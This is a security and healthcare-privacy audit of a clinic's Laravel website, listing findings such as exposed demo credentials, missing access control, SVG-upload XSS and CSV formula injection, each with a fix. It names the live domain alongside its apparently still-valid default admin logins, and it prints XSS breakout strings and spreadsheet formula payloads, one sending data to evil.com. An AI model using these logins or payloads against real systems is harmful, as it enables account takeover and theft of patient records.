# 04 — Cybersecurity & Healthcare Privacy Audit: Maxcare Clinics

**Audit Standards Referenced:** OWASP Top 10 (2021), OWASP ASVS v4.0 (Level 2), Healthcare Data Protection Best Practices (HIPAA-aligned safeguards & Pakistan Personal Data Protection Bill principles / PHC & PMDC ethical advertising & patient confidentiality standards).

---

## 1. Executive Risk Summary

| Risk Rating | Count | Key Exposures |
|---|---|---|
| **CRITICAL** | 3 | Live production demo credentials displayed on `/login`; Complete absence of RBAC enforcement across `/admin/*`; Stored XSS via unsanitized `.svg` uploads in `public/uploads/`. |
| **HIGH** | 6 | Unthrottled login endpoint; Unvalidated dynamic settings & JSON-LD XSS breakout; CSV Formula Injection; Plaintext PHI storage with no access audit trail; Missing HTTP security headers & PHP version disclosure; Missing Privacy Policy / Patient Consent records. |
| **MEDIUM** | 5 | Universal `$guarded = []` mass-assignment posture; Unpinned third-party CDNs without SRI hashes; EXIF metadata leakage in clinical photo uploads; Unvalidated booking slot/state tampering; Lack of password reset, session timeout policies, and MFA. |
| **LOW** | 3 | Public `/up` health endpoint disclosure; Tracked `public/uploads/` binaries in Git; Hardcoded local DB/dev defaults in `.env.example`. |

---

## 2. Detailed Vulnerability Findings

### [SEC-01] CRITICAL — Default Admin Credentials Publicly Disclosed on Live Production
- **Evidence:** [resources/views/auth/login.blade.php](file:///c:/xampp/htdocs/maxcare_clinic/resources/views/auth/login.blade.php#L65-L69) — verified live on `https://maxcareclinics.pk/login` on `2026-12-24`:
  ```html
  Default Demo Accounts:
  admin@maxcareclinics.pk / password
  reception@maxcareclinics.pk / password
  ```
- **OWASP Category:** A07:2021 — Identification and Authentication Failures.
- **Impact:** Complete administrative takeover, theft/export of all patient appointments and medical notes, website defacement, and Stored XSS injection against all clinic visitors.
- **Remediation:** Immediately remove credential hints from `login.blade.php`, force password rotation for all production staff accounts (minimum 14-char high-entropy passwords), and enforce password change on first login.

### [SEC-02] CRITICAL — Broken Access Control (Zero RBAC Enforcement)
- **Evidence:** [routes/web.php](file:///c:/xampp/htdocs/maxcare_clinic/routes/web.php#L34) protects all 24 `/admin/*` endpoints solely with `Route::middleware(['auth'])`. `spatie/laravel-permission` is installed with 4 roles (`Super Admin`, `Clinic Staff / Receptionist`, `Doctor`, `Patient`), **0 permissions**, and **zero middleware/Policy checks** anywhere in `app/` or `bootstrap/app.php`.
- **OWASP Category:** A01:2021 — Broken Access Control.
- **Impact:** Any authenticated account (including a `Patient` or `Doctor` once patient registration is introduced) can modify clinic branding, delete treatments/doctors, export the full patient appointment CSV, and alter system settings.
- **Remediation:** Register Spatie middleware aliases in `bootstrap/app.php`, seed granular permissions (`appointments.view`, `appointments.export`, `settings.manage`, `doctors.manage`, etc.), enforce role/permission middleware on route groups, and implement Laravel **Policies** for every model (including object-level scoping so Doctors see only their own assigned patients/appointments).

### [SEC-03] CRITICAL — Stored Cross-Site Scripting (XSS) via Unrestricted SVG File Uploads
- **Evidence:**
  - [ClinicSettingAdminController.php](file:///c:/xampp/htdocs/maxcare_clinic/app/Http/Controllers/Admin/ClinicSettingAdminController.php#L22)
  - [ServiceAdminController.php](file:///c:/xampp/htdocs/maxcare_clinic/app/Http/Controllers/Admin/ServiceAdminController.php#L30)
  - [DoctorAdminController.php](file:///c:/xampp/htdocs/maxcare_clinic/app/Http/Controllers/Admin/DoctorAdminController.php#L26)
  - [GalleryAdminController.php](file:///c:/xampp/htdocs/maxcare_clinic/app/Http/Controllers/Admin/GalleryAdminController.php#L27-L28)
- All 4 controllers allow `mimes:jpeg,jpg,png,webp,svg` and write raw files directly into `public/uploads/*` via `$file->move()` using the client's original extension.
- **OWASP Category:** A03:2021 — Injection / Stored XSS.
- **Impact:** An SVG file can embed `<script>` tags or event handlers (`onload="..."`). Serving it directly from `https://maxcareclinics.pk/uploads/...` executes arbitrary JavaScript in the site's origin, allowing session hijacking and admin account compromise.
- **Remediation:**
  1. Disallow `svg` uploads for clinical/user media (accept only raster `jpg,jpeg,png,webp` re-encoded via GD/Imagick/Intervention Image, which also strips EXIF/GPS metadata and polyglot payloads).
  2. If SVG logos are strictly required for Super Admins, sanitize with `enshrined/svg-sanitize` AND serve with `Content-Security-Policy: default-src 'none'; sandbox`.
  3. Store uploads via Laravel's `Storage` disk with randomized UUID filenames (`Str::uuid()`), never trusting `$file->getClientOriginalExtension()`.

### [SEC-04] HIGH — Unthrottled Staff Login & Missing Account Protection
- **Evidence:** [routes/web.php](file:///c:/xampp/htdocs/maxcare_clinic/routes/web.php#L30) defines `POST /login` with **no `throttle` middleware** and no `RateLimiter` in `AuthController::login()`.
- **OWASP Category:** A07:2021 — Identification and Authentication Failures.
- **Impact:** Unlimited online brute-force and credential-stuffing attacks against staff accounts.
- **Remediation:** Enforce dual-key rate limiting (`email|ip`: max 5 attempts/minute with exponential lockout), add TOTP-based 2FA/MFA for `Super Admin`, `Doctor`, and `Receptionist` roles, and log failed/successful authentication events.

### [SEC-05] HIGH — Unvalidated Settings Injection & JSON-LD Script Breakout (XSS)
- **Evidence:**
  - [ClinicSettingAdminController.php](file:///c:/xampp/htdocs/maxcare_clinic/app/Http/Controllers/Admin/ClinicSettingAdminController.php#L32-L47) accepts every key in `$request->except(['_token', 'site_logo_file'])` with **no validation** and creates arbitrary `clinic_settings` rows.
  - [layouts/app.blade.php](file:///c:/xampp/htdocs/maxcare_clinic/resources/views/layouts/app.blade.php#L52-L96) interpolates `$clinicSettings` values directly inside `<script type="application/ld+json">` using Blade `{{ }}` (HTML-escaping, NOT JSON-encoding!). A value containing `"` breaks JSON syntax; a value containing `</script><script>alert(1)</script>` or `javascript:` in `google_maps_embed` (`<iframe src="{{ $clinicSettings['google_maps_embed'] }}">`) breaks out of the script/iframe context.
- **OWASP Category:** A03:2021 — Injection.
- **Remediation:** Whitelist exact setting keys with strict `FormRequest` validation (including validating `google_maps_embed` strictly against `https://www.google.com/maps/embed...`), and render JSON-LD via `json_encode($schema, JSON_UNESCAPED_SLASHES | JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT)`.

### [SEC-06] HIGH — CSV Formula Injection in Appointment Export
- **Evidence:** [AppointmentAdminController.php](file:///c:/xampp/htdocs/maxcare_clinic/app/Http/Controllers/Admin/AppointmentAdminController.php#L90-L101) streams untrusted patient fields (`patient_name`, `patient_phone`, `patient_notes`) directly to `fputcsv()`.
- **OWASP Category:** A03:2021 — Injection (CWE-1236).
- **Impact:** A malicious patient entering `=HYPERLINK("http://evil.com/?d="&A2,"Click")` or `=cmd|' /C calc'!A0` in `patient_name` or `patient_notes` executes formulas on receptionists' Windows workstations when opened in Microsoft Excel.
- **Remediation:** Prefix any cell beginning with `=`, `+`, `-`, `@`, `\t`, or `\r` with a leading single quote (`'`) before exporting.

### [SEC-07] HIGH — Unencrypted PHI Storage & Zero Audit Logging
- **Evidence:** `appointments.patient_notes` (prompted as *"Medical History / Clinical Notes"*) is stored as plaintext `TEXT` in MariaDB/MySQL. Zero audit logs record who accessed, changed, or exported patient records.
- **Impact:** Any database dump, backup leak, or compromised staff session exposes sensitive medical histories without accountability.
- **Remediation:**
  1. Encrypt sensitive clinical columns at rest using Laravel's `'encrypted'` model cast (`AES-256-CBC` / `APP_KEY` with key rotation support).
  2. Implement immutable audit logging (`spatie/laravel-activitylog` or custom `audit_logs` table) capturing `actor_id`, `action`, `subject_type`, `subject_id`, `ip_address`, `user_agent`, and `timestamp` for all PHI views, status changes, and exports.
  3. Store private patient documents (lab reports, X-rays, prescriptions, signed consents) exclusively on the `local` (`storage/app/private`) or encrypted S3 disk, served only via time-limited signed URLs after Policy authorization.

### [SEC-08] HIGH — Missing HTTP Security Headers & Server Stack Disclosure
- **Evidence:** Live headers captured from `https://maxcareclinics.pk/` (`2026-12-24`):
  - **Leaked:** `X-Powered-By: PHP/8.3.38`
  - **Missing:** `Strict-Transport-Security` (HSTS), `X-Frame-Options` (`DENY`/`SAMEORIGIN`), `X-Content-Type-Options: nosniff`, `Referrer-Policy: strict-origin-when-cross-origin`, `Permissions-Policy`.
  - **Weak CSP:** Only `Content-Security-Policy: upgrade-insecure-requests` (no `default-src`, `script-src`, `frame-ancestors`, or `object-src` restrictions).
- **Remediation:** Add a dedicated `SecurityHeadersMiddleware`, disable `expose_php = Off` in PHP config (or strip `X-Powered-By` via middleware/header), compile CSS/JS locally via Vite so a strict nonce-based CSP can be enforced without `'unsafe-eval'`.

### [SEC-09] HIGH — Missing Legal Policies & Verifiable Patient Consent
- **Evidence:** `Privacy Policy`, `Terms of Service`, and `Medical Disclaimer` in `layouts/app.blade.php:285-287` all link to `#`. Booking collects patient PII & medical history without an explicit privacy consent checkbox or versioned consent record; Before/After gallery has no patient photo release record.
- **Remediation:** Publish dedicated, legally reviewed Privacy Policy, Terms of Service, and Medical Disclaimer pages; require explicit opt-in consent checkboxes during booking and inquiry submission, persisted with timestamp, IP, and policy version in `patient_consents`.

### [SEC-10] MEDIUM — Additional Hardening Gaps
1. **Mass Assignment (`$guarded = []`):** All 9 domain models disable mass-assignment protection. Switch every model to explicit `$fillable` allow-lists.
2. **Unpinned Third-Party CDNs without SRI:** `cdn.tailwindcss.com`, `alpinejs@3.x.x`, and `lucide@latest` have no `integrity="sha384-..."` attributes and load floating versions. Eliminate all 3 by bundling locally with Vite.
3. **EXIF/GPS Metadata Leakage:** Doctor portraits and patient Before/After photos uploaded via smartphones retain EXIF metadata (location, device, timestamp). Strip EXIF metadata server-side upon upload.
4. **Booking Integrity & Abuse:** `POST /api/booking/store` lacks CAPTCHA/Turnstile/honeypot protection (only `throttle:6,1` per IP, bypassable via distributed IPs) and accepts arbitrary unverified phone/email strings without OTP or email confirmation.
5. **Sensitive Data in Blade JS Attributes:** `admin/services`, `admin/doctors`, and `admin/gallery` embed `{{ json_encode($item) }}` inside HTML attributes (`@click="editData = ..."`), which risks attribute-breakout XSS if unencoded quotes/control chars slip in—use `@js($item)` or `data-*` JSON scripts.

---

## 3. Security Remediation Priority Matrix

| Phase | Action Items | Target Effort |
|---|---|---|
| **Immediate (Day 1 — Emergency Hotfix)** | Remove exposed demo credentials from `/login`, rotate all production passwords, disable `Before/After` SVG uploads, add `throttle:5,1` on `/login`. | 0.5 day |
| **Phase 1 (Foundation Security)** | Enforce Spatie RBAC middleware + Policies, add `SecurityHeadersMiddleware`, replace `$guarded = []` with `$fillable`, sanitize CSV export, lock down `ClinicSettingAdminController` with `FormRequest` allow-list, fix JSON-LD encoding, switch to Vite compiled assets + strict CSP. | 3–4 days |
| **Phase 2 (Healthcare Data & Privacy)** | Encrypt PHI columns, add `audit_logs`, publish Privacy/Terms/Medical Disclaimer pages, add `patient_consents`, move private clinical documents to non-public storage with signed URLs, enable TOTP 2FA for staff, strip EXIF on uploads. | 4–5 days |
| **Phase 3 (Continuous Assurance)** | Automated OWASP ZAP / Larastan / Pest security regression tests in CI/CD, encrypted daily automated database backups with restore drills. | 2 days |
